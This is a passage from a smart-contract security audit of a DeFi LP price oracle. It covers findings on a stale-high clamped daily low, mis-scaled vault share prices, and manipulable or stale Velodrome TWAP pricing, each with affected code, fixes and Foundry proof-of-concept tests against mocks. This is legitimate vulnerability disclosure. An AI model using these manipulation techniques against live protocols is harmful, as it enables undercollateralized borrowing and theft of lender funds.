  function _clampSingleFeedDailyLow(uint256 _currentPrice, uint256 _day) internal returns (uint256 _lowToStore) {
    _lowToStore = _currentPrice;
    if (stable || !_isSingleFeed()) return _lowToStore;

    // freeze this day's floor on its first recorded low
    if (clampFloorDay != _day) {
      clampFloorDay = _day;

      uint256 elapsedDays;
      uint256 anchorLow;
      if (lastValidLowDay == 0) {
        // no prior day to anchor against: anchor to this first reading of the day. The floor is frozen here, so
        // later same-day updates are still bounded without ratcheting, while the first reading is unconstrained.
        anchorLow = _currentPrice;
        elapsedDays = 1;
      } else {
        // anchor to the carry-in low from the last day that recorded one, decayed per elapsed day
        anchorLow = dailyLow[lastValidLowDay];
        elapsedDays = _day - lastValidLowDay;
      }

      if (elapsedDays > MAX_SINGLE_FEED_LOW_DECAY_DAYS) {
        elapsedDays = MAX_SINGLE_FEED_LOW_DECAY_DAYS;
      }

      uint256 floor = anchorLow;
      for (uint256 i = 0; i < elapsedDays;) {
        floor = FixedPointMathLib.mulDivDownFullPrecision(floor, BPS - MAX_SINGLE_FEED_DAILY_LOW_DECREASE_BPS, BPS);
        unchecked {
          i++;
        }
      }
      clampFloor = floor;
    }

    if (clampFloor != 0 && _currentPrice < clampFloor) {
      _lowToStore = clampFloor;
    }
  }
```
</details>

  - `_clampSingleFeedDailyLow()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:34-53](https://github.com/hai-on-op/core/blob/659c73fbf66e046c2a82ec6fd212e87f3b1129a6/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L34-L53), [src/contracts/oracles/PessimisticVeloSingleOracle.sol:137-141](https://github.com/hai-on-op/core/blob/659c73fbf66e046c2a82ec6fd212e87f3b1129a6/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L137-L141)

</summary>

```solidity

  /// @notice Daily low price.
  mapping(uint256 => uint256) public dailyLow; // day => price

  /// @notice Number of times our token's price was checked on a given day.
  mapping(uint256 => uint256) public dailyUpdates; // day => number of updates

  /// @notice Last time the daily low state was updated from live pricing.
  uint256 public lastPriceUpdateTime;

  /// @notice Day of the most recently recorded daily low. Source of the single-feed clamp carry-in anchor.
  uint256 public lastValidLowDay;

  /// @notice Day for which the single-feed daily-low floor is currently frozen.
  /// @dev Internal bookkeeping for the volatile single-feed fail-soft clamp.
  uint256 internal clampFloorDay;

  /// @notice Frozen minimum daily low for the current day on volatile single-feed pools.
  /// @dev All of a day's recorded lows are clamped to this floor, so the bound cannot ratchet intra-day.
  uint256 internal clampFloor;

... [lines 54-136 truncated]

  uint256 internal constant MAX_SINGLE_FEED_DAILY_LOW_DECREASE_BPS = 2000;

  /// @notice Maximum number of elapsed days the single-feed daily-low floor decays over after a keeper gap.
  /// @dev Caps the compounding so a long outage cannot erase the floor entirely on the first update back.
  uint256 internal constant MAX_SINGLE_FEED_LOW_DECAY_DAYS = 3;
```
</details>

  - `dailyLow`
  - `lastValidLowDay`
  - `clampFloorDay`
  - `clampFloor`
  - `MAX_SINGLE_FEED_DAILY_LOW_DECREASE_BPS`
  - `MAX_SINGLE_FEED_LOW_DECAY_DAYS`

### Recommendation
Record the true observed fair-reserves price as the daily low, always. If a sharp drop should trigger a liveness safeguard, handle that concern separately from the solvency-facing read path: either revert and let the relayer turn the failure into invalidity, or expose a distinct shock flag that downstream consumers can inspect. The pessimistic read functions should never return a value above the currently observable fair-reserves price.

As a minimum safeguard, modify `_getAdjustedPrice()` to cap the result by the live fair-reserves price:

```solidity
function _getAdjustedPrice(address _pool) internal view returns (uint256 adjustedPrice) {
  // ... existing sequencer, staleness, and depeg checks ...
  
  uint256 day = currentDay();
  if (dailyUpdates[day] == 0) {
    if (day == 0) revert NoRecentPriceUpdates();
    day -= 1;
    if (dailyUpdates[day] == 0) revert NoRecentPriceUpdates();
  }

  _requirePopulatedPessimisticWindow(day);

  adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day]);
  if (day > 0 && dailyUpdates[day - 1] > 0) {
    adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day - 1]);
  }
  if (useThreeDayLow && day > 1 && dailyUpdates[day - 2] > 0) {
    adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day - 2]);
  }
  if (adjustedPrice == 0) revert NoValidPriceUpdates();

  // Cap by live fair-reserves price so the pessimistic path cannot exceed current observable value
  uint256 livePrice = _getFairReservesPricing(_pool);
  if (livePrice < adjustedPrice) {
    adjustedPrice = livePrice;
  }
}
```

This change preserves the fail-soft liveness property while preventing the oracle from vouching for a stored low that is no longer defensible against the live price. Downstream consumers then receive either the true minimum across the lookback window or the current price, whichever is lower, and can trust that the pessimistic value is not stale-high.

### Proof-of-Concept
<details>
<summary>`test/poc/MockYearnVaultForPoC.sol`:</summary>

```solidity
// SPDX-License-Identifier: GPL-3.0
pragma solidity 0.8.20;

import {IYearnVault} from '@interfaces/external/IYearnVault.sol';

contract MockYearnVaultForPoC is IYearnVault {
  string internal _symbol;
  uint256 internal _pricePerShare;

  constructor(string memory symbol_, uint256 pricePerShare_) {
    _symbol = symbol_;
    _pricePerShare = pricePerShare_;
  }

  function setPricePerShare(uint256 pricePerShare_) external {
    _pricePerShare = pricePerShare_;
  }

  function pricePerShare() external view returns (uint256 _pricePerShare_) {
    return _pricePerShare;
  }

  function symbol() external view returns (string memory _symbol_) {
    return _symbol;
  }
}
```
</details>

**Command:**

`forge test --match-path test/poc/PoC.t.sol -vvv`

**Impact:**

The PoC passes and demonstrates that after a sharp crash in a volatile single-feed pool, honest calls to the real vulnerable oracle keep the pessimistic price path live while reporting a synthetic stale-high LP price instead of the observed live fair-reserves price.

Concretely, the test shows:
- baseline LP price = 400,000,000 and relayed vault price = 4e18
- after a 95% fed-side reserve crash, the live fair-reserves LP price drops below the stored pessimistic value, but `getCurrentPoolPrice(true)` still reports the clamped daily low of 320,000,000
- one day later under the same crashed state, the oracle still reports a stale-high 256,000,000 instead of the lower live LP value
- the real `YearnVeloVaultRelayer` continues to return a valid collateral price (`3.2e18`, then `2.56e18`) that is higher than the fair vault value derived from the live LP price

This demonstrates concrete solvency-facing overvaluation at the relayer boundary: downstream collateral integrations consuming this oracle path can keep accepting an overstated collateral value for multiple days during market stress.

<a id="m-01-yearn-vault-share-prices-are-mis-scaled-for-non-18-decimal-vault-shares"></a>

## <span style="color:#eab308; font-weight:700;">M-01</span> Yearn vault share prices are mis-scaled for non-18-decimal vault shares

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

Severity: <span style="color:#eab308; font-weight:600;">Medium</span> ≈ Impact: <span style="color:#f97316; font-weight:600;">High</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
The `getCurrentVaultPriceV3()` and `getCurrentVaultPriceV2()` functions price vault shares by converting a hardcoded `1e18` amount of raw share units into LP assets rather than using the vault share token's actual decimals. When a vault's share token has fewer than 18 decimals, the oracle overstates the price by orders of magnitude, enabling borrowing far above the real LP backing if used for collateral valuation.

### Description
The oracle validates that a vault's underlying asset matches the configured Velodrome LP token but does not check or use the vault share token's `decimals()` value when computing the price of one whole vault share. Both vault pricing paths reuse the `DECIMALS` constant (1e18) as the share amount:

- In `PessimisticVeloSingleOracle.sol:217-228`, `getCurrentVaultPriceV3()` calls `vault.convertToAssets(DECIMALS)` where `DECIMALS` is 1e18.
- In `PessimisticVeloSingleOracle.sol:238-249`, `getCurrentVaultPriceV2()` passes `DECIMALS` to `ShareValueHelper.sharesToAmount(_vault, DECIMALS)` at line 245.

For an ERC4626-style or Yearn V2 vault with 6 share decimals, one whole vault token is represented by 1e6 raw share units. The correct calculation would convert 1e6 raw share units to LP assets and multiply by the LP price. Instead, the oracle converts 1e18 raw share units—equivalent to 1e12 whole vault tokens—resulting in a price overstatement by a factor of 1e12. A downstream collateral system expecting the price of one whole vault token would treat the overvalued price as backing for the actual 1e6 raw share units deposited, allowing an attacker to borrow against inflated collateral value and create unrecoverable bad debt.

The `IYearnVaultV2` interface at `src/interfaces/external/IYearnVaultV2.sol:9` exposes a `decimals()` function, but the oracle never calls it. The ERC4626 standard also provides `decimals()` via `IERC20Metadata`, yet the V3 path ignores it.

### Impact Explanation
If a non-18-decimal Yearn or ERC4626 vault backed by the configured Velodrome LP is used as collateral, the oracle returns the value of 1e18 raw vault share units rather than one whole vault token. For a 6-decimal vault this overstates the price by 1e12, allowing borrowing far above the real LP backing and creating unrecoverable bad debt in downstream collateral systems. Conversely, vaults with more than 18 share decimals are undervalued, which may unnecessarily reduce borrowing power or trigger excessive liquidations.

### Likelihood Explanation
The mispricing is deterministic once a non-18-decimal vault is queried, but practical exploitation requires a downstream consumer to onboard or accept such a vault for collateral valuation, which in the expected HAI collateral flow is likely a permissioned governance decision. Common Yearn vaults over 18-decimal LP tokens may also use 18 share decimals, constraining live reachability.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:217-228](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L217-L228)

</summary>

```solidity
  function getCurrentVaultPriceV3(address _vault, bool _usePessimisticPricing) external view returns (uint256) {
    IERC4626 vault = IERC4626(_vault);
    address _pool = vault.asset();
    if (_pool != pool) {
      revert WrongVaultForPool();
    }

    if (_usePessimisticPricing) {
      return (_getAdjustedPrice(_pool) * vault.convertToAssets(DECIMALS)) / DECIMALS;
    } else {
      return (_getFairReservesPricing(_pool) * vault.convertToAssets(DECIMALS)) / DECIMALS;
    }
```
</details>

  - `getCurrentVaultPriceV3()` function

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:238-249](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L238-L249)

</summary>

```solidity
  function getCurrentVaultPriceV2(address _vault, bool _usePessimisticPricing) external view returns (uint256) {
    IYearnVaultV2 vault = IYearnVaultV2(_vault);
    address _pool = vault.token();
    if (_pool != pool) {
      revert WrongVaultForPool();
    }

    if (_usePessimisticPricing) {
      return (_getAdjustedPrice(_pool) * ShareValueHelper.sharesToAmount(_vault, DECIMALS)) / DECIMALS;
    } else {
      return (_getFairReservesPricing(_pool) * ShareValueHelper.sharesToAmount(_vault, DECIMALS)) / DECIMALS;
    }
```
</details>

  - `getCurrentVaultPriceV2()` function

<details>
<summary>

[src/interfaces/external/IYearnVaultV2.sol:9](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/interfaces/external/IYearnVaultV2.sol#L9)

</summary>

```solidity
  function decimals() external view returns (uint256);
```
</details>

  - `decimals()` function interface (unused)

<details>
<summary>

[src/libraries/ShareValueHelper.sol:32-37](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/libraries/ShareValueHelper.sol#L32-L37)

</summary>

```solidity
  function sharesToAmount(address _vault, uint256 _shares) internal view returns (uint256) {
    uint256 totalSupply = IYearnVaultV2(_vault).totalSupply();
    if (totalSupply == 0) return _shares;

    uint256 freeFunds = calculateFreeFunds(_vault);
    return ((_shares * freeFunds) / totalSupply);
```
</details>

  - `sharesToAmount()` helper function

### Recommendation
Read the vault share token's actual decimals and use `10 ** decimals` as the share amount when converting to LP assets. For `getCurrentVaultPriceV2()`, retrieve the vault decimals from the `IYearnVaultV2` interface:

```solidity
function getCurrentVaultPriceV2(address _vault, bool _usePessimisticPricing) external view returns (uint256) {
  IYearnVaultV2 vault = IYearnVaultV2(_vault);
  address _pool = vault.token();
  if (_pool != pool) {
    revert WrongVaultForPool();
  }

  uint256 shareUnit = 10 ** vault.decimals();
  uint256 assetsPerShare = ShareValueHelper.sharesToAmount(_vault, shareUnit);
  
  if (_usePessimisticPricing) {
    return (_getAdjustedPrice(_pool) * assetsPerShare) / DECIMALS;
  } else {
    return (_getFairReservesPricing(_pool) * assetsPerShare) / DECIMALS;
  }
}
```

For `getCurrentVaultPriceV3()`, query decimals via the ERC20Metadata extension:

```solidity
function getCurrentVaultPriceV3(address _vault, bool _usePessimisticPricing) external view returns (uint256) {
  IERC4626 vault = IERC4626(_vault);
  address _pool = vault.asset();
  if (_pool != pool) {
    revert WrongVaultForPool();
  }

  uint256 shareUnit = 10 ** IERC20Metadata(_vault).decimals();
  uint256 assetsPerShare = vault.convertToAssets(shareUnit);

  if (_usePessimisticPricing) {
    return (_getAdjustedPrice(_pool) * assetsPerShare) / DECIMALS;
  } else {
    return (_getFairReservesPricing(_pool) * assetsPerShare) / DECIMALS;
  }
}
```

Alternatively, if the protocol only intends to support 18-decimal vault shares, explicitly enforce `vault.decimals() == 18` and revert otherwise. This makes the implicit scaling assumption enforceable and prevents silent collateral misvaluation.

### Proof-of-Concept
<details>
<summary>`test/poc/VaultDecimalsPoC.t.sol`:</summary>

```solidity
// SPDX-License-Identifier: GPL-3.0
pragma solidity 0.8.20;

import {PessimisticVeloSingleOracle} from '@contracts/oracles/PessimisticVeloSingleOracle.sol';
import {PoCBase, MockChainlinkFeed, MockVeloPool} from './PoC.t.sol';

/// @notice Minimal ERC4626-compatible vault surface used by PessimisticVeloSingleOracle.
/// @dev The vault is intentionally standards-compliant for a 6-decimal share token:
///      one whole vault share (1e6 raw units) converts to one 18-decimal LP token.
contract SixDecimalERC4626Vault {
  address public immutable asset;
  uint8 public immutable decimals = 6;

  uint256 internal constant SHARE_SCALE = 1e6;
  uint256 internal constant ASSETS_PER_WHOLE_SHARE = 1e18;

  constructor(address _asset) {
    asset = _asset;
  }

  function convertToAssets(uint256 _shares) external pure returns (uint256 _assets) {
    return (_shares * ASSETS_PER_WHOLE_SHARE) / SHARE_SCALE;
  }
}

/// @notice Minimal Yearn V2-compatible vault surface used by ShareValueHelper.
/// @dev totalSupply is one whole 6-decimal share and totalAssets is one 18-decimal LP token,
///      so one whole vault share is correctly worth one LP token.
contract SixDecimalYearnV2Vault {
  address public immutable token;
  uint256 public immutable decimals = 6;
  uint256 public immutable totalSupply = 1e6;
  uint256 public immutable totalAssets = 1e18;
  uint256 public immutable lockedProfit = 0;
  uint256 public immutable lockedProfitDegradation = 0;
  uint256 public immutable lastReport;

  constructor(address _token) {
    token = _token;
    lastReport = block.timestamp;
  }

  function pricePerShare() external pure returns (uint256) {
    return 1e18;
  }
}

contract VaultDecimalsPoC is PoCBase {
  uint256 internal constant OVERVALUATION_FACTOR = 1e12; // 1e18 raw shares / 1e6 raw shares

  function _deployOneLpIsTwoDollarOracle() internal returns (PessimisticVeloSingleOracle _oracle, uint256 _poolPrice) {
    _mockSequencerUp();

    MockVeloPool mockPool = _newMockPool(address(uint160(0x1000)), address(uint160(0x2000)), false, 1e18, 1e18);
    mockPool.setConstantObservations(1e18, 1e18, POINTS + 1);

    MockChainlinkFeed feed0 = _newFeed(100_000_000); // $1, 8 decimals
    MockChainlinkFeed feed1 = _newFeed(100_000_000); // $1, 8 decimals

    _oracle = _deployOracle(address(mockPool), address(feed0), address(feed1), POINTS);
    _poolPrice = _oracle.getCurrentPoolPrice(false);

    // The mock pool has one token0 and one token1 backing one LP token; both tokens are $1.
    assertEq(_poolPrice, 200_000_000);
  }

  function test_poc_v3Non18DecimalVaultIsOvervaluedByOneTrillion() public {
    (PessimisticVeloSingleOracle oracle, uint256 poolPrice) = _deployOneLpIsTwoDollarOracle();
    SixDecimalERC4626Vault vault = new SixDecimalERC4626Vault(oracle.pool());

    uint256 rawSharesInOneWholeVaultToken = 10 ** vault.decimals();
    uint256 correctPrice = (poolPrice * vault.convertToAssets(rawSharesInOneWholeVaultToken)) / 1e18;
    uint256 oracleReportedPrice = oracle.getCurrentVaultPriceV3(address(vault), false);

    assertEq(correctPrice, poolPrice);
    assertEq(oracleReportedPrice, correctPrice * OVERVALUATION_FACTOR);

    // A consumer treating the return value as the price of one whole 6-decimal vault token would
    // allow debt far above the actual collateral value. Even 50% reported LTV exceeds true value.
    uint256 reportedBorrowableAt50PercentLtv = oracleReportedPrice / 2;
    assertGt(reportedBorrowableAt50PercentLtv, correctPrice);
  }

  function test_poc_v2Non18DecimalVaultIsOvervaluedByOneTrillion() public {
    (PessimisticVeloSingleOracle oracle, uint256 poolPrice) = _deployOneLpIsTwoDollarOracle();
    SixDecimalYearnV2Vault vault = new SixDecimalYearnV2Vault(oracle.pool());

    uint256 rawSharesInOneWholeVaultToken = 10 ** vault.decimals();
    uint256 correctAssets = (rawSharesInOneWholeVaultToken * vault.totalAssets()) / vault.totalSupply();
    uint256 correctPrice = (poolPrice * correctAssets) / 1e18;
    uint256 oracleReportedPrice = oracle.getCurrentVaultPriceV2(address(vault), false);

    assertEq(correctAssets, 1e18);
    assertEq(correctPrice, poolPrice);
    assertEq(oracleReportedPrice, correctPrice * OVERVALUATION_FACTOR);

    uint256 reportedBorrowableAt50PercentLtv = oracleReportedPrice / 2;
    assertGt(reportedBorrowableAt50PercentLtv, correctPrice);
  }
}
```
</details>

**Command:**

`forge test --match-path test/poc/VaultDecimalsPoC.t.sol -vvv`

**Impact:**

The PoC passes and demonstrates that both getCurrentVaultPriceV3 and getCurrentVaultPriceV2 overvalue a valid 6-decimal vault share by 1e12. The oracle reports the value of 1e18 raw shares instead of one whole vault token, which is 1e6 raw shares for a 6-decimal vault. The test also shows that a downstream 50% LTV consumer of the reported value would allow borrowing above the true collateral value.

<a id="m-02-stale-velodrome-observations-can-poison-one-feed-lp-pricing"></a>

## <span style="color:#eab308; font-weight:700;">M-02</span> Stale Velodrome observations can poison one-feed LP pricing

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

Severity: <span style="color:#eab308; font-weight:600;">Medium</span> ≈ Impact: <span style="color:#f97316; font-weight:600;">High</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
When a Velodrome pool has a Chainlink feed for only one token, the oracle prices the other token from historical pool observations without checking freshness. An attacker can skew the last stored observations, restore current reserves, and allow normal operators to record the stale-derived LP value into multi-day pessimistic pricing state, overvaluing or undervaluing collateral by orders of magnitude.

### Description
`getTwapPrice()` at `PessimisticVeloSingleOracle.sol:323-346` computes a marginal price from the last `points` Velodrome observations by setting `length = observationLength() - 1` and iterating `i = length - points` through `length`. It uses observation timestamps only to calculate interval averages (`timeElapsed = nextObservation.timestamp - currentObservation.timestamp`) and never verifies that `observations(length).timestamp` is recent relative to `block.timestamp`.

When `getTokenPrices()` at `PessimisticVeloSingleOracle.sol:349-363` finds that only `token0Feed` or `token1Feed` is set, it calls `getTwapPrice()` to derive the unfed token's USD price from the fed token. This derived price is then combined with current reserves in `_getFairReservesPricing()` to value the LP token. When any approved operator calls `updatePrice()`, `_updatePrice()` at `PessimisticVeloSingleOracle.sol:380-394` records the result into `dailyLow[currentDay()]` if it is the day's lowest value. Later, `_getAdjustedPrice()` at `PessimisticVeloSingleOracle.sol:401-428` returns the minimum across a two- or three-day window, preserving stale-derived lows without requiring continuous pool manipulation.

An attacker skews the pool reserve ratio across enough observation intervals to poison the last `points` observations, then restores current reserves or stops manipulating. If no further pool activity creates newer observations, the last sampled observation remains old. When a routine operator next calls `updatePrice()`, the oracle treats the stale manipulated TWAP as current price discovery, computes an inflated or deflated LP value from honest current reserves, and persists that value into multi-day state.

### Impact Explanation
For deployments where one pool token lacks a Chainlink feed, the oracle derives that token's USD price from Velodrome observations and uses it to value LP collateral. The PoC shows identical current reserves priced more than 30x higher by the one-feed oracle than by a dual-feed reference oracle because the one-feed path accepted a stale, attacker-skewed observation window that was over 29 days old. A collateral consumer relying on the one-feed oracle would extend more than 30x the correct borrow limit, accumulating protocol bad debt when the price later normalizes. Conversely, low-side manipulation can trigger unfair liquidations or persistent collateral devaluation across multiple days through the pessimistic daily-low mechanism.

### Likelihood Explanation
The vulnerable configuration is supported but not universal: it requires one token without a Chainlink feed and a pool with low enough organic activity that the attacker's manipulated observations can remain the most recent stored samples without newer honest observations replacing them. Deep liquidity, active trading, arbitrage, or third parties refreshing pool observations substantially reduce or block the attack window, but the oracle itself imposes no freshness bounds.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:323-346](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L323-L346)

</summary>

```solidity
  function getTwapPrice(address _token, uint256 _tokenAmount) public view returns (uint256 twapPrice) {
    IVeloPool poolContract = IVeloPool(pool);

    uint256 length = poolContract.observationLength() - 1;
    uint256 i = length - points;

    for (; i < length;) {
      IVeloPool.Observation memory nextObservation = poolContract.observations(i + 1);
      IVeloPool.Observation memory currentObservation = poolContract.observations(i);
      uint256 timeElapsed = nextObservation.timestamp - currentObservation.timestamp;
      uint256 reserve0Average =
        (nextObservation.reserve0Cumulative - currentObservation.reserve0Cumulative) / timeElapsed;
      uint256 reserve1Average =
        (nextObservation.reserve1Cumulative - currentObservation.reserve1Cumulative) / timeElapsed;

      twapPrice += _getMarginalAmountOut(_token, _tokenAmount, reserve0Average, reserve1Average);

      unchecked {
        i++;
      }
    }

    twapPrice /= points;
  }
```
</details>

  - `getTwapPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:349-363](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L349-L363)

</summary>

```solidity
  function getTokenPrices() public view returns (uint256 price0, uint256 price1) {
    // check if we have chainlink feeds or TWAP for each token
    if (token0Feed != address(0)) {
      price0 = getChainlinkPrice(0); // returned with 8 decimals
      if (token1Feed != address(0)) {
        price1 = getChainlinkPrice(1); // returned with 8 decimals
      } else {
        // get twap price for token1. this is the amount of token1 we would get from 0.01 token0
        price1 = (price0 * decimals1) / (getTwapPrice(token0, decimals0 / 100) * 100);
      }
    } else if (token1Feed != address(0)) {
      price1 = getChainlinkPrice(1); // returned with 8 decimals
      // get twap price for token0. this is the amount of token0 we would get from 0.01 token1
      price0 = (price1 * decimals0) / (getTwapPrice(token1, decimals1 / 100) * 100);
    }
```
</details>

  - `getTokenPrices()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:380-394](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L380-L394)

</summary>

```solidity
  function _updatePrice() internal {
    // get current fair reserves pricing
    uint256 currentPrice = _getFairReservesPricing(pool);

    // increment our counter whether we store the price or not
    uint256 day = currentDay();
    dailyUpdates[day] += 1;

    // store price if it's today's low
    uint256 todaysLow = dailyLow[day];
    if (todaysLow == 0 || currentPrice < todaysLow) {
      dailyLow[day] = currentPrice;
      emit RecordDailyLow(currentPrice);
    }
  }
```
</details>

  - `_updatePrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:401-428](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L401-L428)

</summary>

```solidity
  function _getAdjustedPrice(address _pool) internal view returns (uint256 adjustedPrice) {
    // start off with our standard price
    uint256 day = currentDay();

    // if we haven't updated yet today, pretend it's yesterday instead
    if (dailyUpdates[day] == 0) {
      day -= 1;
      if (dailyUpdates[day] == 0) {
        revert NoRecentPriceUpdates();
      }
    }

    // get today's low
    uint256 todaysLow = dailyLow[day];

    // get yesterday's low
    uint256 yesterdaysLow = dailyLow[day - 1];

    // calculate price based on two-day low
    adjustedPrice = todaysLow > yesterdaysLow && yesterdaysLow > 0 ? yesterdaysLow : todaysLow;

    // if using three-day low, compare again
    if (useThreeDayLow) {
      uint256 dayBeforeYesterdaysLow = dailyLow[day - 2];
      adjustedPrice =
        adjustedPrice > dayBeforeYesterdaysLow && dayBeforeYesterdaysLow > 0 ? dayBeforeYesterdaysLow : adjustedPrice;
    }
  }
```
</details>

  - `_getAdjustedPrice()`

### Recommendation
Add explicit freshness validation before using Velodrome observations for token pricing. Require the latest sampled observation timestamp to be within a configured `maxTwapStaleness` of `block.timestamp`, and revert from `getTwapPrice()` or `getTokenPrices()` when the check fails:

```solidity
function getTwapPrice(address _token, uint256 _tokenAmount) public view returns (uint256 twapPrice) {
  IVeloPool poolContract = IVeloPool(pool);
  uint256 length = poolContract.observationLength() - 1;
  
  // Ensure the newest observation is recent
  IVeloPool.Observation memory latestObservation = poolContract.observations(length);
  if (block.timestamp - latestObservation.timestamp > maxTwapStaleness) {
    revert StaleTwapObservations();
  }
  
  uint256 i = length - points;
  // ... rest of function
}
```

Bound the minimum and maximum duration of the sampled TWAP window to prevent both excessively short manipulation periods and indefinite historical windows. Where the underlying pool exposes a safe non-view update mechanism, consider requiring operators to refresh pool oracle state before recording daily lows. Prefer independent feeds for both tokens when available, reserving pool-derived TWAP pricing for deployments with strict freshness, liquidity, and activity constraints.

### Proof-of-Concept
<details>
<summary>`test/poc/StaleObservationsPoC.t.sol`:</summary>

```solidity
// SPDX-License-Identifier: GPL-3.0
pragma solidity 0.8.20;

import {PessimisticVeloSingleOracle} from '@contracts/oracles/PessimisticVeloSingleOracle.sol';
import {MockChainlinkFeed, MockVeloPool, PoCBase} from './PoC.t.sol';

/// @notice Small extension of the PoC template mock to model a normal pool state
/// change that does not append fresh oracle observations.
contract AdjustableMockVeloPool is MockVeloPool {
  constructor(address t0, address t1, bool stable_, uint256 dec0, uint256 dec1)
    MockVeloPool(t0, t1, stable_, dec0, dec1)
  {}

  function setReservesWithoutObservations(uint256 reserve0_, uint256 reserve1_) external {
    reserve0 = reserve0_;
    reserve1 = reserve1_;
  }
}

contract StaleObservationsPoC is PoCBase {
  function test_staleManipulatedObservationsOvervalueOneFeedLpAndDailyLow() public {
    address attacker = address(0xA11CE);
    address routineOperator = address(0xB0B);

    vm.warp(30 days);
    _mockSequencerUp();

    MockChainlinkFeed usdcFeed = _newFeed(1e8); // $1 USDC, fresh Chainlink anchor
    MockChainlinkFeed honestToken1Feed = _newFeed(1e8); // $1 reference feed for the same pool state

    AdjustableMockVeloPool mockPool = new AdjustableMockVeloPool(USDC, VELO, false, 1e6, 1e18);
    mockPool.setTotalSupply(1e18);

    // The last four Velodrome TWAP windows are attacker-skewed: token1 appears
    // 1000x more expensive than USDC (1,000,000 USDC : 1,000 token1).
    uint256[] memory manipulatedR0 = new uint256[](POINTS);
    uint256[] memory manipulatedR1 = new uint256[](POINTS);
    for (uint256 i; i < POINTS; i++) {
      manipulatedR0[i] = 1_000_000e6;
      manipulatedR1[i] = 1_000e18;
    }
    vm.prank(attacker);
    mockPool.setObservationsWithReserves(manipulatedR0, manipulatedR1, 30 minutes);

    // Much later, current reserves are back to an honest 1:1 value, but no fresh
    // observations have been appended. The oracle should not treat the old TWAP
    // window as current price discovery.
    vm.prank(attacker);
    mockPool.setReservesWithoutObservations(1_000_000e6, 1_000_000e18);
    uint256 latestObservationTimestamp = mockPool.observations(POINTS).timestamp;
    assertGt(block.timestamp - latestObservationTimestamp, 29 days, 'TWAP window is stale');

    PessimisticVeloSingleOracle vulnerableOracle =
      _deployOracle(address(mockPool), address(usdcFeed), address(0), POINTS);
    PessimisticVeloSingleOracle honestDualFeedOracle =
      _deployOracle(address(mockPool), address(usdcFeed), address(honestToken1Feed), POINTS);

    (, uint256 staleTwapToken1Price) = vulnerableOracle.getTokenPrices();
    assertGt(staleTwapToken1Price, 999e8, 'stale TWAP prices token1 near $1000 instead of $1');

    uint256 honestLpPrice = honestDualFeedOracle.getCurrentPoolPrice(false);
    uint256 staleLpPrice = vulnerableOracle.getCurrentPoolPrice(false);

    // Impact: with identical current reserves, the one-feed oracle overvalues the
    // LP by ~sqrt(1000). A collateral consumer would extend >30x the correct
    // borrow limit from the stale observation window.
    assertGt(staleLpPrice, honestLpPrice * 30, 'LP collateral price is materially overvalued');

    vulnerableOracle.setOperator(routineOperator, true);
    vm.prank(routineOperator);
    vulnerableOracle.updatePrice();

    uint256 day = vulnerableOracle.currentDay();
    assertEq(vulnerableOracle.dailyLow(day), staleLpPrice, 'operator recorded stale price as daily low');
    assertEq(vulnerableOracle.getCurrentPoolPrice(true), staleLpPrice, 'pessimistic path serves poisoned daily low');
  }
}
```
</details>

**Command:**

`forge test --match-path test/poc/StaleObservationsPoC.t.sol -vvv`

**Impact:**

The PoC demonstrates that stale, attacker-skewed Velodrome observations are accepted as current TWAP input by the real PessimisticVeloSingleOracle. With identical current reserves, the one-feed oracle overvalues the LP by more than 30x versus a dual-feed reference oracle, then a normal approved operator records the poisoned value into dailyLow and getCurrentPoolPrice(true) serves it through the pessimistic path.

<a id="m-03-self-referential-single-feed-velodrome-twap-can-overvalue-lp-collateral"></a>

## <span style="color:#eab308; font-weight:700;">M-03</span> Self-referential single-feed Velodrome TWAP can overvalue LP collateral

Status: <span style="color:#6d28d9; font-weight:600; white-space:nowrap;">Acknowledged</span>

Severity: <span style="color:#eab308; font-weight:600;">Medium</span> ≈ Impact: <span style="color:#f97316; font-weight:600;">High</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
When a Velodrome LP oracle is configured with a Chainlink feed for only one of the two pool tokens, it derives the missing token's USD price by inverting a TWAP from the same pool being valued. An attacker who skews that pool's reserve ratio over the observation window can inflate the derived token price and therefore the reported LP collateral value, creating a path to undercollateralized borrowing in downstream lending systems.

### Description
